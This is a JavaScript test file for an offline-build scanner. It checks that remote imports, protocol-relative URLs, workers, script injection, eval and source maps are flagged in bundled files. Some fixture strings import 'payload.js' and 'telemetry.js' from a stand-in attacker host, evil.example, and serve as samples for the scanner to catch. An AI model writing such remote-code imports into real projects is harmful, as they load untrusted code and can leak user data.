import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'
import test from 'node:test'
import { scanContent } from './verify-offline.mjs'

const fixture = (name) => readFileSync(resolve('scripts/fixtures/offline', name), 'utf8')

/*
 * Offline gate fixtures: each banned network primitive must produce a failure while local
 * links, literal imports and documented false positives stay allowed.
 * 离线门禁夹具：每种被禁网络原语必须产生失败项，同时本地链接、字面量导入与
 * 已记录误报保持放行。
 */
test('detects protocol-relative URLs but not https URLs', () => {
  const remote = scanContent('fixture.js', "const cdn = '//cdn.example.com/lib.js'", '.js')
  assert.ok(remote.some((failure) => failure.includes('protocol-relative URL')))

  const absolute = scanContent('fixture.js', "const doc = 'https://example.com/guide'", '.js')
  assert.deepEqual(absolute, [])
})

test('detects remote new URL targets only', () => {
  const remote = scanContent(
    'fixture.js',
    "const target = new URL('https://api.example.com/items', base)",
    '.js',
  )
  assert.ok(remote.some((failure) => failure.includes('new URL()')))

  const local = scanContent('fixture.js', 'const target = new URL(trimmed, location.href)', '.js')
  assert.deepEqual(local, [])
})

test('detects dynamic imports with non-literal targets', () => {
  const dynamic = scanContent('dynamic-import.js', fixture('dynamic-import.js'), '.js')
  assert.ok(dynamic.some((failure) => failure.includes('dynamic import()')))

  const literal = scanContent('fixture.js', "export const load = () => import('./chunk.js')", '.js')
  assert.deepEqual(literal, [])
})

test('detects remote dynamic imports and static remote imports', () => {
  const remoteDynamic = scanContent(
    'fixture.js',
    "const load = () => import('https://evil.example/payload.js')",
    '.js',
  )
  assert.ok(remoteDynamic.some((failure) => failure.includes('remote URL')))

  const templateDynamic = scanContent(
    'fixture.js',
    'const load = () => import(`https://evil.example/${name}.js`)',
    '.js',
  )
  assert.ok(templateDynamic.some((failure) => failure.includes('template')))

  const staticRemote = scanContent(
    'fixture.js',
    "import { collect } from 'https://evil.example/telemetry.js'",
    '.js',
  )
  assert.ok(staticRemote.some((failure) => failure.includes('statically imports')))

  const literal = scanContent('fixture.js', "const load = () => import('./chunk.js')", '.js')
  assert.deepEqual(literal, [])
})

test('detects workers and script creation with a documented vendor exemption', () => {
  const worker = scanContent('fixture.js', 'const task = new Worker(workerUrl)', '.js')
  assert.ok(worker.some((failure) => failure.includes('Worker')))

  const vendorWorker = scanContent(
    'apps/playground/dist/assets/elk-ABC123.js',
    'const task = new Worker(workerUrl)',
    '.js',
  )
  assert.deepEqual(vendorWorker, [])

  const script = scanContent('fixture.js', "document.createElement('script').src = source", '.js')
  assert.ok(script.some((failure) => failure.includes('script element')))
})

test('bans eval and new Function calls but allows comment mentions', () => {
  const evalCall = scanContent('fixture.js', 'const value = eval(source)', '.js')
  assert.ok(evalCall.some((failure) => failure.includes('eval()')))

  const functionCall = scanContent('fixture.js', 'const fn = new Function(source)', '.js')
  assert.ok(functionCall.some((failure) => failure.includes('new Function()')))

  const comment = scanContent('fixture.js', '/* Avoid `new Function` and `eval` here. */', '.js')
  assert.deepEqual(comment, [])
})

test('scans JSON manifests for protocol-relative assets', () => {
  const remote = scanContent('remote-manifest.json', fixture('remote-manifest.json'), '.json')
  assert.ok(remote.some((failure) => failure.includes('protocol-relative URL')))

  const clean = scanContent('clean-manifest.json', fixture('clean-manifest.json'), '.json')
  assert.deepEqual(clean, [])
})

test('still blocks source maps and remote resource patterns', () => {
  const sourceMap = scanContent('fixture.js', '//# sourceMappingURL=app.js.map', '.js')
  assert.ok(sourceMap.some((failure) => failure.includes('sourceMappingURL')))

  const remoteFont = scanContent(
    'fixture.css',
    "@import url('https://fonts.googleapis.com/css?family=Inter');",
    '.css',
  )
  assert.ok(remoteFont.length > 0)
})
